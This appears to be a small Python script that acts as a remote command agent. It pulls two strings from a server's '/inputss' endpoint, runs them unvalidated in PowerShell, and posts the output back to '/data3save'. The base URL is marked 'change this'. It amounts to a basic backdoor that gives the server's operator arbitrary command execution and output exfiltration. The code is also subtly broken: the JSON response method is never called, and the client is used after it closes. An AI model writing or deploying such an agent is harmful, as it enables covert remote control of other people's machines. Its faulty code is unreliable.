from source.server.server import data3save
import httpx
import subprocess
##joke
print("hello world")

#httpx
BASE_URL = "https://127.0.0.1:8443" #change this 

with httpx.Client(verify="cert.pem", timeout=60.0) as client:
    r = client.get(f"{BASE_URL}/inputss")
    r.raise_for_status()
    inputss = r.json

    Parameterz = inputss["data1"]
    commandz = inputss["data2"]

#command run
result = subprocess.run(
    ["powershell", "-NoProfile", "-Command", Parameterz, commandz],
    capture_output=True,
    text=True,
    encoding="utf-8",
    errors="replace",
)
#send
if result.returncode == 0:
    data3 = result.stdout
else: 
    data3 = result.stderr

data3save = data3

sendme = client.post(f"{BASE_URL}/data3save", json={"data3":data3})
sendme.raise_for_status()



